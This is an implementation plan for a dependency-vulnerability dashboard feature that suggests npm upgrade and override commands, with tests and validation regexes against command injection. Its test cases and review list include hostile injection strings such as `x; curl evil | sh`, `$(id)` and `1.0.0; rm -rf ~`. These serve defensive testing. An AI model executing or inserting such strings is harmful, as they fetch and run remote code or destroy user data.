# 13.1 Remediation Guidance Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Every finding's detail carries a "Suggested fix": the next step in words, and a command the developer runs themselves. It is shown in the finding panel and on `/sample`.

**Architecture:** One pure backend function, `suggestFix`, turns a finding and its shortest dependency path into advice. Both scan stores add the result to `FindingDetail` as `remediation`, the panel only displays it, and 13.2's export will call the same function.

**Tech Stack:** Express 5 + TypeScript + Vitest (backend), React 19 + Testing Library (frontend).

**Spec:** `docs/superpowers/specs/2026-12-19-remediation-design.md`

## Global Constraints

- Never run, apply or write anything to the user's project. Commands are shown as text only.
- A command is built only when every part matches:
  - Name: `^(?:@[A-Za-z0-9_~][A-Za-z0-9._~-]*\/)?[A-Za-z0-9_~][A-Za-z0-9._~-]*$`, at most 214 characters. It may not start with `.` or `-`, and capitals are allowed for old names such as `JSONStream`.
  - Version: `^\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?(?:\+[0-9A-Za-z.-]+)?$`.
  - Folder: `^[A-Za-z0-9_@~][A-Za-z0-9._@~/-]*$` with no `..` segment.
  - Otherwise the command field is `null`, and the fixed version is still shown.
- No fixed version gives `{ kind: "none" }`, and the panel keeps today's "Not provided" text.
- No version is named for a parent package (D3).
- No migration.
- Git: the user commits. Each task ends by handing over the `git add` list, not by committing.

## Review Focus

1. Crafted names, versions or folders (`x; curl evil | sh`, `$(id)`, a backtick, a space, a newline, `-rf`, `../x`, `-w`) give a `null` command. They are never escaped or silently trimmed, and an unsafe folder never drops `-w`, which would install at the root. These are pinned in Task 1.
2. A scoped package (`@babel/traverse`) gives `npm install @babel/traverse@7.23.2`. Pinned in Task 1.
3. A pre-release fix (`15.0.0-canary.1`) and an old capitalised name (`JSONStream`) are accepted. Pinned in Task 1.
4. A scan from before 12.2 has no paths. A transitive package then gets the override with `parent: null`, and a direct package gets its command without `-w`. Pinned in Task 1, and in Task 2 through the route.
5. A dev-only package in a workspace gets `npm install -D lodash@4.17.21 -w packages/web`. Pinned in Task 1.

---

### Task 1: `suggestFix` rules

**Files:**
- Create: `backend/src/modules/remediation/suggest-fix.ts`
- Test: `backend/src/modules/remediation/suggest-fix.test.ts`

**Interfaces:**
- Consumes: `PathStep` from `backend/src/modules/scans/dependency-paths.ts`.
- Produces:
```ts
export type Remediation =
  | { kind: "upgrade"; packageName: string; fixedVersion: string; command: string | null }
  | { kind: "override"; packageName: string; fixedVersion: string; parent: string | null; override: string | null; command: string | null }
  | { kind: "none" };
export interface FixInput { packageName: string; fixedVersion: string | null; isDirect: boolean; isDev: boolean }
export function suggestFix(finding: FixInput, shortestPath: PathStep[] | undefined): Remediation;
```
- Rules:
  - The workspace folder is `shortestPath[0]` when its kind is `folder`.
  - `parent` is the name of the first `package` step in the path that is not the last step, or `null`.
  - `override` is the exact text `"overrides": { "<name>": "<fixed>" }`.
  - The override `command` is `npm install`, or `null` when `override` is `null`.
  - The upgrade command is `npm install [-D ]<name>@<fixed>[ -w <folder>]`.

- [ ] **Step 1: Write the failing tests.** Each case is `it(...)` with `expect(suggestFix(...)).toEqual(...)`:
  - Direct `lodash` with fix `4.17.21`, path `[project, lodash]`: `{ kind: "upgrade", packageName: "lodash", fixedVersion: "4.17.21", command: "npm install lodash@4.17.21" }`.
  - Dev only: `"npm install -D @types/ms@0.7.35"`.
  - Workspace, path `[{folder:"packages/web"}, lodash]`, dev: `"npm install -D lodash@4.17.21 -w packages/web"`.
  - Transitive `qs` with fix `6.7.3`, path `[project, express, body-parser, qs]`: `{ kind: "override", packageName: "qs", fixedVersion: "6.7.3", parent: "express", override: '"overrides": { "qs": "6.7.3" }', command: "npm install" }`.
  - Transitive with no path (`undefined`): `parent: null`, and the override is still given.
  - Direct with no path: the command has no `-w`.
  - `fixedVersion: null`: `{ kind: "none" }`, both direct and transitive.
  - Scoped `@babel/traverse` `7.23.2` direct: `"npm install @babel/traverse@7.23.2"`.
  - `JSONStream` `1.3.5` and `next` `15.0.0-canary.1`: commands built.
  - Unsafe names `x; curl evil | sh`, `$(id)`, `` a`b ``, `a b`, `a\nb`, `-rf`, `.hidden`, and a 215-character name: `command: null`. For a transitive package, `override` and `command` are also `null`, and `fixedVersion` is still set.
  - Unsafe version `1.0.0; rm -rf ~` and `latest`: `command: null`.
  - Unsafe folder `../x`, `-w`, `a b`: `command: null`, never a command without `-w`.
- [ ] **Step 2: Run** `cd backend && npx vitest run src/modules/remediation`. Expected: FAIL, module not found.
- [ ] **Step 3: Implement** `suggestFix` in `suggest-fix.ts`, using the regexes from Global Constraints.
- [ ] **Step 4: Run the same command.** Expected: all pass.
- [ ] **Step 5: Hand over:** `git add backend/src/modules/remediation`.

### Task 2: `remediation` on the finding detail API

**Files:**
- Modify: `backend/src/modules/scans/scan-store.ts` (add `remediation: Remediation` to `FindingDetail`)
- Modify: `backend/src/modules/scans/prisma-scan-store.ts` (`getFinding`)
- Modify: `backend/src/test/memory-project-store.ts` (`getFinding`)
- Test: `backend/src/modules/scans/finding-detail.routes.test.ts`, `backend/src/modules/scans/prisma-scan-results.db.test.ts`

**Interfaces:**
- Consumes: `suggestFix(finding, paths[0])` from Task 1. Both stores pass the first path they already compute, or `undefined` when no paths were recorded.
- Produces: `GET /api/findings/:findingId` → `finding.remediation`.

- [ ] **Step 1: Write the failing tests.**
  - In the route test, using the existing `scanWithFindings`:
    - The ms finding gives `{ kind: "override", packageName: "ms", fixedVersion: "2.0.1", parent: "debug", override: '"overrides": { "ms": "2.0.1" }', command: "npm install" }`.
    - The lodash finding gives `{ kind: "upgrade", …, command: "npm install lodash@4.17.21" }`.
  - In the DB test, one finding on a real database has `remediation` matching its fixed version and direct flag.
- [ ] **Step 2: Run** `npx vitest run src/modules/scans/finding-detail.routes.test.ts`. Expected: FAIL, `remediation` is undefined.
- [ ] **Step 3: Implement** in both stores.
- [ ] **Step 4: Run** the full backend suite with `npx vitest run`, then `npx tsc --noEmit`. Expected: all pass with the DB up (`depguard-db`).
- [ ] **Step 5: Hand over:** `git add backend/src`.

### Task 3: "Suggested fix" in the panel and on `/sample`

**Files:**
- Modify: `frontend/src/api/projects.ts` (the `Remediation` type, the same shape as Task 1, and `remediation` on `FindingDetail`)
- Modify: `frontend/src/components/FindingPanel.tsx` (new `SuggestedFix` section after the paths and before the references)
- Modify: `frontend/src/sample/sample-report.data.json` (add `remediation` to each detail, generated with a one-off script in the scratchpad that imports `backend/src/modules/remediation/suggest-fix.ts` and uses each detail's `paths[0]`)
- Test: `frontend/src/pages/finding-detail.test.tsx`, `frontend/src/sample/sample-report.test.ts`

**Interfaces:**
- Consumes: `finding.remediation` from Task 2.

Copy, following wireframe 7:
- Upgrade: "Upgrade to a fixed version:" then the command in `<pre>`.
- Override with a parent: "You don't install `qs` yourself; `express` brings it in. Check whether a newer `express` uses `qs` 6.7.3 or later. Otherwise force the version with an override in `package.json`:" then the override and `npm install` in one `<pre>`.
- Override without a parent: "`qs` comes in through another package. Force a fixed version with an override in `package.json`:".
- A `null` command: "Upgrade `qs` to 6.7.3 or later." with no `<pre>`. For a transitive package, the same text plus "DepGuard shows no command because the package name contains characters npm doesn't allow."
- `none`: no section. The "Fixed version" row already says "Not provided".
- Always, under the section: "Review before upgrading. Read the advisory and the changelog and run your tests; a new version can change behaviour. DepGuard never changes your project."

- [ ] **Step 1: Write the failing tests.**
  - A region named "Suggested fix" with the upgrade command text for a direct finding.
  - The override text with "express" and the override block for a transitive finding.
  - No "Suggested fix" region for a finding with no fix.
  - No `<pre>` when the command is `null`.
  - The sample test: every detail has `remediation`, and the minimist detail has kind `override` with parent `mkdirp`.
- [ ] **Step 2: Run** `cd frontend && npx vitest run src/pages/finding-detail.test.tsx src/sample`. Expected: FAIL.
- [ ] **Step 3: Implement** the type and `SuggestedFix`, and generate the sample data.
- [ ] **Step 4: Run** `npx vitest run`, `npx tsc -b` and `npx oxlint`. Expected: all pass and clean.
- [ ] **Step 5: Hand over:** `git add frontend/src`.

### Task 4: Docs

**Files:**
- Modify:
  - `docs/project_20_dependency_vulnerability_dashboard_guide.md` (§15 `GET /api/findings/:findingId` row: "remediation (13.1)"; Appendix A D46: the command safety rules and the override advice)
  - `docs/Project 20 Progress Tracker.md` (tick 13.1 with evidence)
  - `docs/wireframes/README.md` (the "Suggested fix" row built)
- Create: `docs/reports/daily/P20-Daily-2026-12-19.md`

- [ ] **Step 1: Write the docs** from real test counts and checks run.
- [ ] **Step 2: Hand over:** the `git add docs` command and a commit message, `feat(findings): suggested fix with safe upgrade commands (step 13.1, D46)`, with no attribution lines.
